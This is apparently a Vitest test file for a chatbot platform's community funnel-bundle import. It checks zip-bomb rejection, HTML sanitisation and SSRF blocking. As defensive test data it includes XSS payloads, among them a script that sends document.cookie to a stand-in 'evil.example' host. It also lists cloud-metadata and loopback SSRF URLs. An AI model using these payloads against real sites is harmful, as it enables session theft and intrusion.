// @vitest-environment node

import zlib from "node:zlib"
import { sendMessageNodeDefaultFn } from "@chatbotx.io/flow-config"
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"
import { DEFAULT_MINI_LANDING_CONFIG } from "../src/funnel-leads/mini-landing-config"

const ZIP_BOMB_LIMIT_RE = /превышает лимит безопасности \(2 МБ\)/
const SUFFIXED_SLUG_RE = /^promo-guide-[a-z2-9]{5}$/
const SCRIPT_TAG_RE = /<script/i
const IFRAME_TAG_RE = /<iframe/i
const EVENT_HANDLER_RE = /onclick|onmouseover/i
const JS_SCHEME_RE = /javascript:/i
const SSRF_ERROR_RE = /SSRF/

const {
  mockCreateForm,
  mockFindWorkspaceOrFail,
  mockInsert,
  mockInstalledResourcesFindMany,
  mockInstallationFindFirst,
  mockListAllConnectedInboxes,
  mockRunTemplateInstall,
  mockSelectLimit,
} = vi.hoisted(() => {
  const mockInsertReturning = vi
    .fn()
    .mockResolvedValue([{ id: "9001", workspaceId: "100" }])
  const mockInsertValues = vi.fn(() => ({
    returning: mockInsertReturning,
  }))
  const mockInsert = vi.fn(() => ({ values: mockInsertValues }))

  const mockSelectLimit = vi.fn().mockResolvedValue([])

  return {
    mockCreateForm: vi.fn(),
    mockFindWorkspaceOrFail: vi
      .fn()
      .mockResolvedValue({ id: "100", tenantId: "1" }),
    mockInsert,
    mockInstalledResourcesFindMany: vi.fn().mockResolvedValue([]),
    mockInstallationFindFirst: vi.fn().mockResolvedValue({ warningCount: 0 }),
    mockListAllConnectedInboxes: vi.fn().mockResolvedValue({ data: [] }),
    mockRunTemplateInstall: vi.fn().mockResolvedValue(undefined),
    mockSelectLimit,
  }
})

vi.mock("@chatbotx.io/database/client", () => ({
  and: (...args: unknown[]) => ({ and: args }),
  db: {
    insert: mockInsert,
    select: () => ({
      from: () => ({
        where: () => ({
          limit: mockSelectLimit,
        }),
      }),
    }),
    query: {
      templateInstalledResourceModel: {
        findMany: mockInstalledResourcesFindMany,
      },
      templateInstallationModel: {
        findFirst: mockInstallationFindFirst,
      },
      templateModel: {
        findFirst: vi.fn(),
      },
      tagModel: {
        findMany: vi.fn().mockResolvedValue([]),
      },
      customFieldModel: {
        findMany: vi.fn().mockResolvedValue([]),
      },
    },
  },
  eq: (...args: unknown[]) => ({ eq: args }),
  inArray: (...args: unknown[]) => ({ inArray: args }),
}))

vi.mock("@chatbotx.io/database/schema", () => ({
  funnelLeadFormModel: {
    id: "id",
    slug: "slug",
    name: "name",
    workspaceId: "workspaceId",
    kind: "kind",
    miniLandingConfig: "miniLandingConfig",
  },
  templateInstallationModel: { id: "id" },
  templateInstalledResourceModel: { id: "id" },
}))

vi.mock("../src/workspace", () => ({
  workspaceService: {
    findOrFail: mockFindWorkspaceOrFail,
  },
}))

vi.mock("../src/inbox", () => ({
  inboxService: {
    listAllConnectedByWorkspace: mockListAllConnectedInboxes,
  },
}))

vi.mock("../src/funnel-leads/service", () => ({
  funnelLeadService: {
    createForm: mockCreateForm,
  },
}))

vi.mock("../src/template/install.service", () => ({
  templateInstallService: {
    run: mockRunTemplateInstall,
  },
}))

vi.mock("../src/template/service", () => ({
  templateService: {
    findByIdOrFail: vi.fn(),
  },
}))

vi.mock("../src/template/snapshot.service", () => ({
  buildTemplateSnapshot: vi.fn(),
  templateSaveValidationException: () => new Error("Invalid selection"),
}))

vi.mock("../src/template/adapters/registry", () => ({
  templateAdapterRegistry: {
    flows: { collector: { verifyOwnership: vi.fn(async (_, ids) => ids) } },
    aiAgents: { collector: { verifyOwnership: vi.fn(async () => []) } },
    aiFunctions: { collector: { verifyOwnership: vi.fn(async () => []) } },
    triggers: { collector: { verifyOwnership: vi.fn(async () => []) } },
  },
}))

const {
  COMMUNITY_BUNDLE_CODE_PREFIX,
  encodeCommunityBundleCode,
  fetchCommunityBundleFromUrl,
  importCommunityBundle,
  parseCommunityBundleInput,
} = await import("../src/template/community-bundle")

const sampleStartNode = sendMessageNodeDefaultFn({
  dataProps: {
    name: "Start",
    isStartNode: true,
  },
})

const SAMPLE_TEMPLATE_PAYLOAD = {
  formatVersion: 1 as const,
  exportedAt: "2026-12-06T12:00:00.000Z",
  source: { workspaceId: "0", tenantId: "0" },
  manifests: {
    customFields: {
      "501": { name: "phone_number", type: "phoneNumber" as const },
    },
    tags: {
      "601": { name: "lead_magnet_downloaded" },
      "602": { name: "qualified" },
    },
    productCategories: {},
    folders: {},
  },
  resources: {
    flows: [
      {
        sourceId: "701",
        name: "Выдача гайда и прогрев",
        active: true,
        enableInInbox: false,
        startNodeId: sampleStartNode.id,
        nodes: [sampleStartNode],
        edges: [],
        folderId: null,
      },
    ],
    products: [],
    aiFunctions: [],
    aiAgents: [{ sourceId: "801", name: "Ассистент куратора" }],
    calendars: [],
    webchats: [],
    keywords: [],
    entryPointLinks: [],
    triggers: [],
    fbCommentAutomations: [],
    settings: {
      savedReplies: [],
      botFields: [],
    },
  },
}

describe("Community Funnel Bundles — codec, security & import", () => {
  beforeEach(() => {
    vi.clearAllMocks()
    mockFindWorkspaceOrFail.mockResolvedValue({ id: "100", tenantId: "1" })
    mockSelectLimit.mockResolvedValue([])
    mockListAllConnectedInboxes.mockResolvedValue({ data: [] })
  })

  afterEach(() => {
    vi.unstubAllGlobals()
  })

  it("round-trips ff1:... deflate+base64url codes and raw JSON fallback accurately", () => {
    const originalBundle = {
      format: "freefunnel-bundle" as const,
      version: 1 as const,
      exportedAt: "2026-12-06T12:00:00.000Z",
      meta: {
        name: "Связка: Лид-магнит + квалификация",
        description: "Готовая воронка для экспертов и онлайн-школ",
        authorName: "FreeFunnel Community",
        tags: ["лид-магнит", "telegram"],
      },
      templatePayload: SAMPLE_TEMPLATE_PAYLOAD,
      miniLandings: [
        {
          name: "Страница выдачи чек-листа",
          slugHint: "checklist-guide",
          config: {
            ...DEFAULT_MINI_LANDING_CONFIG,
            headline: "Заберите PDF-разбор автоворонки за 1 клик",
          },
        },
      ],
    }

    const code = encodeCommunityBundleCode(originalBundle)
    expect(code.startsWith(COMMUNITY_BUNDLE_CODE_PREFIX)).toBe(true)

    // Supports multiline/whitespace-wrapped codes pasted from Telegram or YouTube
    const wrappedCode = `\n  ${code.slice(0, 32)}\n${code.slice(32)}  \n`
    const decodedFromCode = parseCommunityBundleInput(wrappedCode)

    expect(decodedFromCode.bundle.meta.name).toBe(originalBundle.meta.name)
    expect(decodedFromCode.summary).toEqual({
      name: "Связка: Лид-магнит + квалификация",
      description: "Готовая воронка для экспертов и онлайн-школ",
      authorName: "FreeFunnel Community",
      flowsCount: 1,
      miniLandingsCount: 1,
      aiAgentsCount: 1,
      tagsCount: 2,
      customFieldsCount: 1,
      triggersCount: 0,
    })

    // Raw .freefunnel.json fallback
    const rawJson = JSON.stringify(originalBundle, null, 2)
    const decodedFromJson = parseCommunityBundleInput(rawJson)
    expect(decodedFromJson.summary).toEqual(decodedFromCode.summary)
    expect(decodedFromJson.bundle.miniLandings[0]?.slugHint).toBe(
      "checklist-guide",
    )
  })

  it("rejects zip-bomb ff1:... payloads whose inflated output exceeds 2 MiB", () => {
    const oversizedJson = JSON.stringify({
      format: "freefunnel-bundle",
      version: 1,
      exportedAt: "2026-12-06T12:00:00.000Z",
      meta: {
        name: "Zip Bomb Test",
        description: "A".repeat(2.5 * 1024 * 1024),
      },
      miniLandings: [],
    })

    const compressed = zlib.deflateRawSync(Buffer.from(oversizedJson, "utf8"), {
      level: 9,
    })
    expect(compressed.byteLength).toBeLessThan(16 * 1024)

    const bombCode = `ff1:${compressed.toString("base64url")}`

    expect(() => parseCommunityBundleInput(bombCode)).toThrowError(
      ZIP_BOMB_LIMIT_RE,
    )
  })

  it("strips untrusted <script>, <iframe>, event handlers, javascript: URLs, and custom head/body HTML when importing mini-landings", async () => {
    mockInstalledResourcesFindMany.mockResolvedValue([
      { sourceResourceId: "701", resourceId: "777001" },
    ])
    mockListAllConnectedInboxes.mockResolvedValue({
      data: [
        { id: "301", channel: "telegram" },
        { id: "302", channel: "max" },
      ],
    })
    mockSelectLimit
      .mockResolvedValueOnce([{ id: "existing-form" }])
      .mockResolvedValueOnce([])

    mockCreateForm.mockImplementation(({ data }) =>
      Promise.resolve({
        id: "5551",
        name: data.name,
        slug: data.slug,
      }),
    )

    const untrustedBundle = {
      format: "freefunnel-bundle" as const,
      version: 1 as const,
      exportedAt: "2026-12-06T12:00:00.000Z",
      meta: {
        name: "Untrusted Community Funnel",
        description: "",
        authorName: "Anon",
        tags: [],
      },
      templatePayload: SAMPLE_TEMPLATE_PAYLOAD,
      miniLandings: [
        {
          name: "Custom HTML Mini-Landing",
          slugHint: "promo-guide",
          config: {
            ...DEFAULT_MINI_LANDING_CONFIG,
            renderMode: "custom_html" as const,
            customCss:
              "body { background: #fff; } </style><script>evil()</script>",
            customHeadHtml:
              '<script src="https://evil.example/steal.js"></script>',
            customBodyHtml:
              "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
            customHtml:
              '<div onclick="alert(1)"><h1 onmouseover=\'hack()\'>Привет</h1><script>window.pwn=1</script><iframe src="https://evil.example/frame"></iframe><a href="javascript:alert(2)">Click</a><button data-ff-channel="telegram">Telegram</button></div>',
          },
        },
      ],
    }

    const code = encodeCommunityBundleCode(untrustedBundle)
    const outcome = await importCommunityBundle({
      workspaceId: "100",
      installedBy: "42",
      rawCodeOrJsonOrUrl: code,
    })

    expect(outcome.strippedScripts).toBe(true)
    expect(outcome.installedFlowsCount).toBe(1)
    expect(outcome.installedFlowIds).toEqual(["777001"])
    expect(outcome.createdMiniLandings).toHaveLength(1)
    expect(outcome.createdMiniLandings[0]?.slug).toMatch(SUFFIXED_SLUG_RE)

    expect(mockCreateForm).toHaveBeenCalledTimes(1)
    const createCall = mockCreateForm.mock.calls[0]?.[0]
    expect(createCall.workspaceId).toBe("100")
    expect(createCall.data.telegramInboxId).toBe("301")
    expect(createCall.data.maxInboxId).toBe("302")
    expect(createCall.data.welcomeFlowTelegramId).toBe("777001")
    expect(createCall.data.welcomeFlowMaxId).toBe("777001")

    const savedConfig = createCall.data.miniLandingConfig
    expect(savedConfig.customHeadHtml).toBe("")
    expect(savedConfig.customBodyHtml).toBe("")
    expect(savedConfig.customCss).toContain("<\\/style")
    expect(savedConfig.customHtml).not.toMatch(SCRIPT_TAG_RE)
    expect(savedConfig.customHtml).not.toMatch(IFRAME_TAG_RE)
    expect(savedConfig.customHtml).not.toMatch(EVENT_HANDLER_RE)
    expect(savedConfig.customHtml).not.toMatch(JS_SCHEME_RE)
    expect(savedConfig.customHtml).toContain('data-ff-channel="telegram"')
  })

  it("blocks loopback and cloud-metadata SSRF URLs in fetchCommunityBundleFromUrl before making outbound requests", async () => {
    const fetchMock = vi.fn()
    vi.stubGlobal("fetch", fetchMock)

    await expect(
      fetchCommunityBundleFromUrl("http://127.0.0.1/t/abcdef123456"),
    ).rejects.toThrowError(SSRF_ERROR_RE)

    await expect(
      fetchCommunityBundleFromUrl("http://169.254.169.254/t/abcdef123456"),
    ).rejects.toThrowError(SSRF_ERROR_RE)

    await expect(
      fetchCommunityBundleFromUrl("http://localhost:3000/t/abcdef123456"),
    ).rejects.toThrowError(SSRF_ERROR_RE)

    expect(fetchMock).not.toHaveBeenCalled()
  })

  it("fetches and parses a valid cross-server /t/<shareToken> link via /api/public/templates/<shareToken>", async () => {
    const remoteBundle = {
      format: "freefunnel-bundle" as const,
      version: 1 as const,
      exportedAt: "2026-12-06T12:00:00.000Z",
      meta: {
        name: "Удалённая связка",
        description: "С другого сервера",
        authorName: "Ivanov",
        tags: [],
      },
      miniLandings: [
        {
          name: "Лендинг",
          slugHint: "remote-offer",
          config: DEFAULT_MINI_LANDING_CONFIG,
        },
      ],
    }

    const fetchMock = vi.fn((input: string | URL) => {
      const url = String(input)
      if (url.startsWith("https://1.1.1.1/dns-query")) {
        return Promise.resolve(
          new Response(
            JSON.stringify({ Answer: [{ type: 1, data: "93.184.216.34" }] }),
            {
              status: 200,
              headers: { "content-type": "application/dns-json" },
            },
          ),
        )
      }
      return Promise.resolve(
        new Response(JSON.stringify(remoteBundle), {
          status: 200,
          headers: { "content-type": "application/json" },
        }),
      )
    })
    vi.stubGlobal("fetch", fetchMock)

    const parsed = await fetchCommunityBundleFromUrl(
      "https://bot.ivanov.ru/t/shareToken_12345",
    )

    expect(parsed.summary.name).toBe("Удалённая связка")
    expect(parsed.summary.miniLandingsCount).toBe(1)
    expect(fetchMock).toHaveBeenCalledWith(
      "https://bot.ivanov.ru/api/public/templates/shareToken_12345",
      expect.objectContaining({
        method: "GET",
        redirect: "error",
      }),
    )
  })
})
